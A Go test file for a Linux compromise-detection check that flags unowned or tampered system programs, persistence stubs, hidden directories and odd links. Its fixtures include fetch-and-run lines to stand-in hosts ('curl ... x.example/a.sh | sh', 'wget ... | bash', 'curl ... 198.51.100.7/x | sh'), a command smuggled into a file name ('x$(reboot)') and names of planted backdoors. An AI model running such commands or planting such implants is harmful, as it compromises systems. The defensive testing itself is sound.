package pkgunowned

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
	"github.com/corvus-gateway/spoor/ioc"
)

const elf = "\x7fELF\x02\x01\x01\x00binary"

// Real content of /usr/sbin/policy-rc.d in the debian:12 container image.
const debianPolicyRCD = `#!/bin/sh

# For most Docker users, "apt-get install" only happens during "docker build",
# where starting services doesn't work and often fails in humorous ways. This
# prevents those failures by stopping the services from attempting to start.

exit 101
`

// Real content of /usr/bin/man in the minimized ubuntu:24.04 image.
const ubuntuManStub = `#!/bin/sh
echo "This system has been minimized by removing packages and content that are"
echo "not required on a system that users do not log into."
echo ""
echo "To restore this content, including manpages, you can run the 'unminimize'"
echo "command. You will still need to ensure the 'man-db' package is installed."
`

// Excerpt of /var/lib/dpkg/diversions from ubuntu:24.04.
const ubuntuDiversions = `/sbin/initctl
/sbin/initctl.distrib
:
/lib/x86_64-linux-gnu/libext2fs.so.2
/lib/x86_64-linux-gnu/libext2fs.so.2.usr-is-merged
libext2fs2t64
/usr/bin/man
/usr/bin/man.REAL
:
`

// mergedUsr builds a Debian/Ubuntu-like merged-/usr root with owned
// programs and libraries.
func mergedUsr(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.Symlink("usr/bin", "/bin").Symlink("usr/sbin", "/sbin").Symlink("usr/lib", "/lib")
	for _, p := range []string{"/usr/bin/ls", "/usr/bin/bash", "/usr/sbin/sshd", "/usr/libexec/coreutils/libstdbuf.so"} {
		fs.File(p, elf+p, 0o755).Owned(p, "pkg", "")
	}
	for _, p := range []string{"/usr/lib/x86_64-linux-gnu/libc.so.6", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "/usr/lib/x86_64-linux-gnu/libpam.so.0.85.1"} {
		fs.File(p, elf+p, 0o644).Owned(p, "pkg", "")
	}
	// dpkg lists the pre-merge name.
	fs.File("/usr/bin/dash", elf, 0o755).Owned("/bin/dash", "dash", "")
	// Alternatives and compatibility links.
	fs.Symlink("/etc/alternatives/editor", "/usr/bin/editor")
	fs.Symlink("libpam.so.0.85.1", "/usr/lib/x86_64-linux-gnu/libpam.so.0")
	return fs
}

func TestDistroDefaultsClean(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/usr/sbin/policy-rc.d", debianPolicyRCD, 0o755)
	fs.File("/usr/bin/man", ubuntuManStub, 0o755)
	fs.File("/usr/sbin/initctl", "#!/bin/sh\nexit 0\n", 0o755)
	fs.File("/usr/bin/man.REAL", elf, 0o755).Owned("/usr/bin/man.REAL", "man-db", "")
	fs.File("/var/lib/dpkg/diversions", ubuntuDiversions, 0o644)
	// Data files are not programs.
	fs.File("/usr/bin/README.txt", "notes", 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/libfoo.so.cache", "data", 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/libc.so", "/* GNU ld script */\nGROUP ( libc.so.6 )\n", 0o644)
	fs.File("/usr/lib/locale/locale-archive", "data", 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/gdk-pixbuf-2.0/2.10.0/loaders.cache", "data", 0o644)
	// RHEL FIPS hmac files: hidden but owned.
	fs.File("/usr/lib64/.libcrypto.so.3.hmac", "abc", 0o644).Owned("/usr/lib64/.libcrypto.so.3.hmac", "openssl-libs", "")
	fs.File("/usr/lib64/libcrypto.so.3", elf, 0o755).Owned("/usr/lib64/libcrypto.so.3", "openssl-libs", "")
	// Out of scope: admin territory and deep trees.
	fs.File("/usr/local/bin/tool", elf, 0o755)
	fs.File("/opt/app/bin/app", elf, 0o755)
	fs.File("/usr/lib/python3/dist-packages/x.cpython-311-x86_64-linux-gnu.so", elf, 0o644)
	fs.File("/usr/lib/node_modules/npm/bin/npm-cli.js", "#!/usr/bin/env node\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Info)
}

func TestMalicious(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/usr/bin/kworkerd", elf, 0o755)
	fs.File("/usr/bin/noexec-elf", elf, 0o644)
	fs.File("/usr/sbin/.hidden", elf, 0o755)
	fs.File("/usr/bin/.cfg", "pool=x", 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/.libsys.so", elf, 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/libprocesshider.so", elf, 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/security/pam_evil.so", elf, 0o644)
	fs.File("/usr/lib64/libsys.so.1", elf, 0o755)
	fs.File("/usr/libexec/foo/bar/helper", elf, 0o755)
	fs.File("/usr/sbin/update-cache", "#!/bin/sh\ncurl -fsSL http://x.example/a.sh | sh\n", 0o755)
	fs.File("/usr/sbin/policy-rc.d", "#!/bin/sh\nwget -q -O- http://x.example/p | bash\nexit 101\n", 0o755)
	fs.File("/usr/bin/top", elf+"trojan", 0o755)
	fs.File("/usr/bin/top.distrib", elf, 0o755).Owned("/usr/bin/top.distrib", "procps", "")
	fs.File("/var/lib/dpkg/diversions", "/usr/bin/top\n/usr/bin/top.distrib\n:\n", 0o644)

	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	want := map[string]check.Severity{
		"/usr/bin/kworkerd":                              check.Review,
		"/usr/bin/noexec-elf":                            check.Review,
		"/usr/sbin/.hidden":                              check.Suspicious,
		"/usr/bin/.cfg":                                  check.Review,
		"/usr/lib/x86_64-linux-gnu/.libsys.so":           check.Suspicious,
		"/usr/lib/x86_64-linux-gnu/libprocesshider.so":   check.Review,
		"/usr/lib/x86_64-linux-gnu/security/pam_evil.so": check.Review,
		"/usr/lib64/libsys.so.1":                         check.Review,
		"/usr/libexec/foo/bar/helper":                    check.Review,
		"/usr/sbin/update-cache":                         check.Suspicious,
		"/usr/sbin/policy-rc.d":                          check.Suspicious,
		"/usr/bin/top":                                   check.Review,
	}
	for p, sev := range want {
		f := checktest.Want(t, got, sev, p)
		if f.Path != p {
			continue
		}
		if f.Verify == "" || f.Benign == "" || f.Fingerprint == "" || f.Evidence["sha256"] == "" {
			t.Errorf("%s: incomplete finding: %+v", p, f)
		}
	}
	if len(got) != len(want) {
		t.Errorf("want %d findings, got:\n%s", len(want), checktest.Dump(got))
	}
	pam := checktest.Find(got, "pam_evil.so")
	if len(pam) == 1 && !strings.Contains(pam[0].Title, "PAM module") {
		t.Errorf("pam title %q", pam[0].Title)
	}
	upd := checktest.Find(got, "update-cache")
	if len(upd) == 1 && !strings.Contains(upd[0].Reason, "downloads a script") {
		t.Errorf("reason %q", upd[0].Reason)
	}
	top := checktest.Find(got, "/usr/bin/top")
	if len(top) == 1 && !strings.Contains(top[0].Evidence["note"], "diversion") {
		t.Errorf("diverted ELF evidence: %v", top[0].Evidence)
	}
}

func TestNonMergedUsrDedup(t *testing.T) {
	// Rocky-like layout: /bin -> usr/bin, but /usr/lib64 is a real
	// directory; the same directory must not be listed twice.
	fs := checktest.NewFS(t)
	fs.Symlink("usr/bin", "/bin").Symlink("usr/lib64", "/lib64")
	fs.File("/usr/bin/x", elf, 0o755)
	fs.File("/usr/lib64/liby.so", elf, 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 2 {
		t.Errorf("want 2 findings, got:\n%s", checktest.Dump(got))
	}
}

func TestKnownMalware(t *testing.T) {
	content := elf + "miner"
	sum := sha256.Sum256([]byte(content))
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "x.sha256"), []byte(hex.EncodeToString(sum[:])+"\tXMRig (miner)\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	db, err := ioc.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	fs := mergedUsr(t)
	fs.IOC = db
	fs.File("/usr/sbin/kdevtmpfsi", content, 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Malicious, "/usr/sbin/kdevtmpfsi")
	if !strings.Contains(f.Title, "XMRig") {
		t.Errorf("title %q", f.Title)
	}
}

func TestNoPackageDB(t *testing.T) {
	fs := mergedUsr(t).NoPackageDB()
	fs.File("/usr/bin/kworkerd", elf, 0o755)
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.None(t, got, check.Info)
	if len(ctx.Notes()) == 0 {
		t.Error("want a note")
	}
}

func TestStableIDAndFingerprint(t *testing.T) {
	run := func(content string) check.Finding {
		fs := mergedUsr(t)
		fs.File("/usr/bin/kworkerd", content, 0o755)
		got := checktest.Run(t, Check{}, fs.Context())
		if len(got) != 1 {
			t.Fatalf("got %s", checktest.Dump(got))
		}
		return got[0]
	}
	a, b := run(elf+"1"), run(elf+"2")
	if a.ID != b.ID || a.Fingerprint == b.Fingerprint {
		t.Errorf("ID %s/%s fingerprint %s/%s", a.ID, b.ID, a.Fingerprint, b.Fingerprint)
	}
}

func TestArchDir(t *testing.T) {
	for _, n := range []string{"x86_64-linux-gnu", "aarch64-linux-gnu", "arm-linux-gnueabihf", "i386-linux-gnu", "x86_64-linux-musl", "powerpc64le-linux-gnu", "s390x-linux-gnu", "riscv64-linux-gnu"} {
		if !archDir.MatchString(n) {
			t.Errorf("%q should be an arch dir", n)
		}
	}
	for _, n := range []string{"systemd", "python3", "gcc", "locale", "x86_64-linux-gnu.bak/x"} {
		if archDir.MatchString(n) {
			t.Errorf("%q is not an arch dir", n)
		}
	}
}

func TestVendorWrapperScript(t *testing.T) {
	fs := mergedUsr(t)
	// Real wrapper generated by the postinst of Oracle's
	// unified-monitoring-agent package (shortened).
	fs.File("/opt/unified-monitoring-agent/embedded/bin/ruby", elf, 0o755).
		Owned("/opt/unified-monitoring-agent/embedded/bin/ruby", "unified-monitoring-agent", "")
	fs.File("/usr/sbin/unified-monitoring-agent", `#!/opt/unified-monitoring-agent/embedded/bin/ruby
ENV["GEM_HOME"]="/opt/unified-monitoring-agent/embedded/lib/ruby/gems/3.3.0/"
ENV["GEM_PATH"]="/opt/unified-monitoring-agent/embedded/lib/ruby/gems/3.3.0/"
load "/opt/unified-monitoring-agent/embedded/bin/fluentd"
`, 0o755)
	// A system interpreter does not make a script trustworthy.
	fs.File("/usr/sbin/sysmon", "#!/bin/sh\n/var/lib/.x/run\n", 0o755)
	// An unowned vendor interpreter does not either.
	fs.File("/opt/evil/bin/python", elf, 0o755)
	fs.File("/usr/bin/evil", "#!/opt/evil/bin/python\nprint(1)\n", 0o755)
	// A vendor interpreter running a known-bad command is not excused.
	fs.File("/usr/bin/vendorbad", "#!/opt/unified-monitoring-agent/embedded/bin/ruby\n`curl http://x.example/a | sh`\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Info, "/usr/sbin/unified-monitoring-agent")
	checktest.Want(t, got, check.Review, "/usr/sbin/sysmon")
	checktest.Want(t, got, check.Review, "/usr/bin/evil")
	checktest.Want(t, got, check.Suspicious, "/usr/bin/vendorbad")
}

// Regression: a packaged interpreter outside /opt (RHEL's
// /usr/libexec/platform-python) must not turn an intruder's script into an
// Info item.
func TestSystemRuntimeNotVendor(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/usr/libexec/platform-python3.6", elf, 0o755).Owned("/usr/libexec/platform-python3.6", "platform-python", "")
	fs.File("/usr/sbin/sysupd", "#!/usr/libexec/platform-python3.6\nimport os\nos.system('/usr/lib/.u/run')\n", 0o755)
	// A link under /opt pointing into the system does not count either.
	fs.Symlink("/usr/libexec/platform-python3.6", "/opt/py/bin/python")
	fs.File("/usr/sbin/sysupd2", "#!/opt/py/bin/python\nprint(1)\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/usr/sbin/sysupd")
	checktest.Want(t, got, check.Review, "/usr/sbin/sysupd2")
}

// Regression: an expected stub path (policy-rc.d, a locally diverted
// command) is skipped only when the script just prints and exits. Before,
// any small script without a heuristic hit was skipped, so a policy-rc.d
// that starts an implant on every service start went unreported.
func TestStubMustBeTrivial(t *testing.T) {
	bad := map[string]string{
		"runs a program":   "#!/bin/sh\n/usr/local/lib/upd.sh\nexit 101\n",
		"command subst":    "#!/bin/sh\necho \"$(/usr/local/lib/upd)\"\nexit 101\n",
		"chained":          "#!/bin/sh\necho ok; /usr/local/lib/upd\nexit 101\n",
		"background":       "#!/bin/sh\necho ok & /usr/local/lib/upd\n",
		"backticks":        "#!/bin/sh\necho `id`\n",
		"other shell":      "#!/usr/bin/python3\nexit 101\n",
		"crlf with cmd":    "#!/bin/sh\r\n/usr/local/lib/upd\r\nexit 101\r\n",
		"redirect to file": "#!/bin/sh\necho x > /etc/cron.d/x\nexit 0\n",
	}
	for name, content := range bad {
		fs := mergedUsr(t)
		fs.File("/usr/sbin/policy-rc.d", content, 0o755)
		got := checktest.Run(t, Check{}, fs.Context())
		if len(checktest.Find(got, "/usr/sbin/policy-rc.d")) != 1 {
			t.Errorf("%s: policy-rc.d not reported:\n%s", name, checktest.Dump(got))
		}
	}
	good := []string{
		debianPolicyRCD,
		"#!/bin/sh\nexit 101\n",
		"#!/bin/sh\r\nexit 101\r\n",
		"#!/bin/sh\necho \"invoke-rc.d disabled\" >&2\nexit 101\n",
		ubuntuManStub,
	}
	for i, content := range good {
		fs := mergedUsr(t)
		fs.File("/usr/sbin/policy-rc.d", content, 0o755)
		got := checktest.Run(t, Check{}, fs.Context())
		checktest.None(t, got, check.Info)
		_ = i
	}
}

// Regression: hidden directories among programs and libraries, and ELF
// executables dropped directly into a library directory, were not seen.
func TestHiddenDirAndLibExecutable(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/usr/bin/.cache/kworker", elf+"k", 0o755)
	fs.File("/usr/lib/x86_64-linux-gnu/.fonts/x", elf+"x", 0o644)
	fs.File("/usr/lib/x86_64-linux-gnu/dbus-update", elf+"d", 0o755)
	// Owned hidden directory (rpm's /usr/lib/.build-id) and a packaged
	// executable in a library directory are fine.
	fs.Mkdir("/usr/lib/.build-id/ab")
	fs.OwnedEntry(pkgdbDir("/usr/lib/.build-id"))
	fs.File("/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", elf+"ld", 0o755).Owned("/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", "libc6", "")
	// A non-executable data file in a library directory is ignored.
	fs.File("/usr/lib/x86_64-linux-gnu/somedata", elf+"data", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/usr/bin/.cache")
	if !strings.Contains(f.Evidence["first_entries"], "kworker") || !strings.HasPrefix(f.Title, "Hidden directory") {
		t.Errorf("hidden dir finding: %+v", f)
	}
	checktest.Want(t, got, check.Suspicious, "/usr/lib/x86_64-linux-gnu/.fonts")
	p := checktest.Want(t, got, check.Review, "/usr/lib/x86_64-linux-gnu/dbus-update")
	if !strings.Contains(p.Title, "System program") {
		t.Errorf("title %q", p.Title)
	}
	checktest.NoneAbout(t, got, check.Info, ".build-id")
	checktest.NoneAbout(t, got, check.Info, "somedata")
	checktest.NoneAbout(t, got, check.Info, "ld-linux")
	if len(got) != 3 {
		t.Errorf("want 3 findings, got:\n%s", checktest.Dump(got))
	}
}

// Regression: file names an intruder chooses must be shell-quoted in the
// Verify command.
func TestVerifyQuotesPaths(t *testing.T) {
	fs := mergedUsr(t)
	p := "/usr/bin/x$(reboot)"
	fs.File(p, elf+"q", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, p)
	if strings.Contains(f.Verify, " /usr/bin/x$(reboot)") {
		t.Errorf("verify not quoted: %q", f.Verify)
	}
}

func FuzzTrivialStub(f *testing.F) {
	f.Add(debianPolicyRCD)
	f.Add(ubuntuManStub)
	f.Add("#!/bin/sh\necho `id`\n")
	f.Fuzz(func(t *testing.T, content string) {
		fs := checktest.NewFS(t)
		fs.File("/s", content, 0o755)
		ok := trivialStub(fs.Context(), "/s")
		// Whatever the content, a stub that passes never contains a
		// command substitution or a command separator.
		if ok && (strings.Contains(content, "$(") || strings.Contains(content, "`")) {
			for _, l := range strings.Split(content, "\n") {
				tl := strings.TrimSpace(l)
				if !strings.HasPrefix(tl, "#") && (strings.Contains(tl, "$(") || strings.Contains(tl, "`")) {
					t.Errorf("accepted %q", content)
				}
			}
		}
	})
}

// pkgdbDir is a package database entry for a directory.
func pkgdbDir(p string) pkgdb.File { return pkgdb.File{Listed: p, Pkg: "filesystem", Dir: true} }

// Regression: symbolic links were skipped entirely, so a command name in
// /usr/bin pointing to /tmp or a hidden directory went unnoticed.
func TestOddLinks(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/tmp/.x/run", elf, 0o755)
	fs.Symlink("/tmp/.x/run", "/usr/bin/updatedb2")
	fs.Symlink("../../var/lib/.cache/k", "/usr/sbin/kworker") // dangling, relative
	fs.Symlink("/home/bob/bin/tool", "/usr/bin/tool")
	fs.Symlink("/root/.local/bin/x", "/usr/lib/x86_64-linux-gnu/libx.so") // ~/.local is "benign hidden"; still a home
	// Owned links and links into system places are fine.
	fs.Symlink("/etc/alternatives/vi", "/usr/bin/vi")
	fs.Symlink("/tmp/pkg-link", "/usr/bin/pkglink").Owned("/usr/bin/pkglink", "weird", "-")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/usr/bin/updatedb2")
	if f.Evidence["target"] != "/tmp/.x/run" {
		t.Errorf("evidence %v", f.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "/usr/sbin/kworker")
	checktest.Want(t, got, check.Review, "/usr/bin/tool")
	checktest.Want(t, got, check.Review, "/usr/lib/x86_64-linux-gnu/libx.so")
	checktest.NoneAbout(t, got, check.Info, "/usr/bin/vi")
	checktest.NoneAbout(t, got, check.Info, "pkglink")
}

// Regression: an unowned program that is an exact copy of a packaged one
// (the original kept aside by PANIX's system-binary backdoor, a renamed
// shell) now says so.
func TestCopyOfPackagedProgram(t *testing.T) {
	fs := mergedUsr(t)
	fs.File("/usr/bin/cat", "#!/bin/bash\n/usr/bin/cat.original \"$@\"\n", 0o755).Owned("/usr/bin/cat", "coreutils", "0123456789abcdef0123456789abcdef")
	fs.File("/usr/bin/cat.original", elf+"/usr/bin/ls", 0o755) // same content as the packaged ls
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/usr/bin/cat.original")
	if f.Evidence["copy_of"] != "/usr/bin/ls (pkg)" || !strings.Contains(f.Reason, "exact copy of /usr/bin/ls") {
		t.Errorf("finding %+v", f)
	}
}

// umaGem is /usr/sbin/unified-monitoring-agent-gem as Oracle Cloud's
// unified-monitoring-agent postinst copies it from the package's own
// /opt/unified-monitoring-agent/usr/sbin (verbatim from an Ubuntu 24.04
// host).
const umaGem = `#!/bin/sh
export GEM_HOME="/opt/unified-monitoring-agent/embedded/lib/ruby/gems/3.3.0/"
export GEM_PATH="/opt/unified-monitoring-agent/embedded/lib/ruby/gems/3.3.0/"
/opt/unified-monitoring-agent/embedded/bin/fluent-gem "$@"
`

const (
	umaGemPath     = "/usr/sbin/unified-monitoring-agent-gem"
	umaGemTemplate = "/opt/unified-monitoring-agent/usr/sbin/unified-monitoring-agent-gem"
)

func TestVendorCopiedScript(t *testing.T) {
	cases := []struct {
		name     string
		owned    bool   // template recorded as a file of the package
		tmplMD5  string // "" = matches, else a different recorded digest
		copy     string // content at umaGemPath
		mode     os.FileMode
		want     check.Severity
		vendorEv bool
	}{
		{"exact copy, package installed", true, "", umaGem, 0o755, check.Info, true},
		{"package not installed", false, "", umaGem, 0o755, check.Review, false},
		{"template changed after install", true, "0123456789abcdef0123456789abcdef", umaGem, 0o755, check.Review, false},
		{"copy differs", true, "", umaGem + "/usr/local/lib/upd &\n", 0o755, check.Review, false},
		{"copy with a malicious line", true, "", umaGem + "curl -s http://198.51.100.7/x | sh\n", 0o755, check.Suspicious, false},
		{"world-writable copy", true, "", umaGem, 0o757, check.Review, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := mergedUsr(t)
			fs.File(umaGemTemplate, umaGem, 0o755)
			if tc.owned {
				fs.Owned(umaGemTemplate, "unified-monitoring-agent", tc.tmplMD5)
			}
			fs.File(umaGemPath, tc.copy, tc.mode)
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, tc.want, umaGemPath)
			if (f.Evidence["vendor"] != "") != tc.vendorEv {
				t.Errorf("evidence %v", f.Evidence)
			}
			if tc.vendorEv && (f.Evidence["package"] != "unified-monitoring-agent" || !strings.Contains(f.Reason, umaGemTemplate)) {
				t.Errorf("finding %+v", f)
			}
		})
	}
}

// The rule is per exact path: the same content under another name, or a
// compiled program at the vendor path, is reported as before.
func TestVendorCopiedScriptExactPath(t *testing.T) {
	fs := mergedUsr(t)
	fs.File(umaGemTemplate, umaGem, 0o755).Owned(umaGemTemplate, "unified-monitoring-agent", "")
	fs.File("/usr/sbin/unified-monitoring-agent-gem2", umaGem, 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/usr/sbin/unified-monitoring-agent-gem2")

	fs = mergedUsr(t)
	fs.File(umaGemTemplate, elf+"gem", 0o755).Owned(umaGemTemplate, "unified-monitoring-agent", "")
	fs.File(umaGemPath, elf+"gem", 0o755)
	got = checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, umaGemPath)
}
